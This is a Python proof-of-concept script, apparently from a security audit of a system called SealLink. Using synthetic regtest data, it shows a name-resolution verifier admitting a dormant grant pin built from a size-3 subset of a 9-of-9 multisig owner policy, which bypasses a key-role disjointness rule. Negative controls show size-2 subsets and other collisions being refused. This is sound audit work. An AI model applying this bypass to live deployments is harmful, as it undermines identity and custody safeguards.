#!/usr/bin/env python3
"""PoC H-13 [Class I — HIGH]: SL-IDEN-003 dormant {"p": H} pin bypass via size-3 subset of 9-of-9 owner_policy (+ Class II Tier-1/Tier-2 spec split-brain).

Citations:
  - Spec: spec/SPEC-03-identity-and-custody.md §1.1-1.2 (L23, L43) vs
          spec/SPEC-02-ledger-and-names.md §3.2(3) (L138) & profiles/PROFILE-artifact-v1.md §3 (L71)
  - Impl: tools/seallink_verifier.py:4086-4096 (_dormant_pin_collides checks only sizes (2, n-1) for n >= 9),
          tools/seallink_verifier.py:4142-4171 (_check_name_value_disjointness defends nostr.names.* & nostr.relays)

Demonstrates:
  - Positive (Class I live exploit): A 9-of-9 owner_policy [pk1..pk9] with a dormant link.grant
    pin {"p": SHA256(JCS({"m": 2, "pks": [x1, x2, x3]}))} (a size-3 proper subset of owner_policy
    x-coordinates!) passes both _check_name_value_disjointness AND full resolve_name (ADMIT!),
    violating SL-IDEN-003 key-role disjointness.
  - Negative control: A size-2 proper subset {"p": SHA256(JCS({"m": 2, "pks": [x1, x2]}))} on the
    exact same 9-of-9 owner_policy IS caught and refused NAME_VALUE_INVALID (as are nostr.names.bob
    and nostr.relays collisions with link.grant, demonstrating the Class II spec gap in SPEC-02/PROFILE-artifact-v1).
"""
from __future__ import annotations

import sys

import seallink_ref as sl
import seallink_verifier as sv


def _mk_chain(tip_h: int = 120, now: int = 1770000000) -> dict:
    tip_hash = sl.sha256(f"blk-{tip_h}".encode()).hex()
    blocks = {sl.sha256(f"blk-{h}".encode()).hex(): h for h in range(0, tip_h + 1)}
    return {
        "network": "regtest",
        "genesis": "00" * 32,
        "tip_height": tip_h,
        "tip_hash": tip_hash,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "comparison_peers": [{"id": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "now": now,
        "clock_watermark": now - 10,
        "clock_source": "operational_memory",
        "tip_header_time": now - 60,
        "tip_first_sight": now - 50,
        "tip_median_time_past": now - 120,
        "credible_utc_interval": [now - 60, now + 60],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": tip_hash, "now": now},
            "end": {"height": tip_h, "hash": tip_hash, "now": now},
        },
        "rebracket_tip": {
            "height": tip_h,
            "hash": tip_hash,
            "now": now,
            "header_time": now - 60,
            "first_sight": now - 50,
        },
        "blocks": blocks,
        "block_times": {str(h): now - 120 - (tip_h - h) * 60 for h in range(0, tip_h + 1)},
        "names": {},
        "name_registrations": {},
        "txs": {},
        "manifests": {},
    }


def main() -> int:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema required"

    v = sv.Tier1Verifier("regtest", "00" * 32)
    pks9 = sorted(sl.compressed_pubkey(sl.deterministic_privkey(f"h13-k9-{i}")) for i in range(9))
    xs9 = [pk[2:] for pk in pks9]
    op9 = {"kind": "multisig", "m": 9, "pks": pks9}
    spk9, _ = sl.compile_script_policy(op9)

    # Size-3 proper subset of 9-of-9 owner_policy x-coordinates (ALL 3 keys belong to owner_policy!)
    sub3_pin = sl.sha256(sl.jcs_encode({"m": 2, "pks": sorted(xs9[:3])})).hex()
    # Size-2 proper subset of the same 9-of-9 owner_policy
    sub2_pin = sl.sha256(sl.jcs_encode({"m": 2, "pks": sorted(xs9[:2])})).hex()

    reg = {"txid": "a0" * 32, "vout": 0}

    def resolve_with_val(val_obj: dict):
        ch = _mk_chain(tip_h=120)
        u0 = {
            "confirmed_height": 100,
            "block_hash": sl.sha256(b"blk-100").hex(),
            "op": "NAME_FIRSTUPDATE",
            "txid": "a0" * 32,
            "vout": 0,
            "owner_policy": op9,
            "firstupdate_self_funded": True,
            "output_script_hex": sl.encode_name_output(
                "NAME_FIRSTUPDATE", spk9, name=b"id/corp9", rand=b"\x01" * 8, value=sl.jcs_encode(val_obj)
            ).hex(),
        }
        ch["names"]["id/corp9"] = {"registration": reg, "updates": [u0]}
        ch["name_registrations"]["id/corp9"] = [ch["names"]["id/corp9"]]
        return v.resolve_name("id/corp9", sv.ChainView(ch), expected_owner_policy=op9, expected_registration=reg)

    # Positive exploit (Class I): size-3 proper-subset dormant pin on 9-of-9 owner_policy EVADES SL-IDEN-003!
    nrec_exp, err_exp = resolve_with_val({"link": {"grant": {"p": sub3_pin}}})
    assert err_exp is None and nrec_exp is not None, f"expected size-3 dormant pin exploit to ADMIT, got {err_exp}"
    print("PASS [positive/Class I]: 9-of-9 owner_policy with size-3 proper-subset dormant {'p': H} pin ADMITTED by resolve_name (SL-IDEN-003 bypass)")

    # Negative controls: size-2 subset IS refused NAME_VALUE_INVALID, and nostr.names.bob / nostr.relays collisions ARE refused!
    _, err_sub2 = resolve_with_val({"link": {"grant": {"p": sub2_pin}}})
    assert err_sub2 == "NAME_VALUE_INVALID", f"expected NAME_VALUE_INVALID on size-2 subset, got {err_sub2}"

    kg = sl.xonly_pubkey(sl.deterministic_privkey("h13-kg"))
    kn = sl.xonly_pubkey(sl.deterministic_privkey("h13-kn"))
    _, err_nbob = resolve_with_val({"link": {"grant": kg}, "nostr": {"names": {"_": kn, "bob": kg}}})
    assert err_nbob == "NAME_VALUE_INVALID", f"expected NAME_VALUE_INVALID on nostr.names.bob==grant, got {err_nbob}"
    _, err_nrel = resolve_with_val({"link": {"grant": kg}, "nostr": {"relays": {kg: ["wss://r.example.com"]}}})
    assert err_nrel == "NAME_VALUE_INVALID", f"expected NAME_VALUE_INVALID on nostr.relays==grant, got {err_nrel}"
    print("PASS [negative control]: size-2 subset, nostr.names.bob==grant, and nostr.relays==grant all refused NAME_VALUE_INVALID (exposing Class II spec contradiction in SPEC-02 §3.2(3) & PROFILE-artifact-v1 §3)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
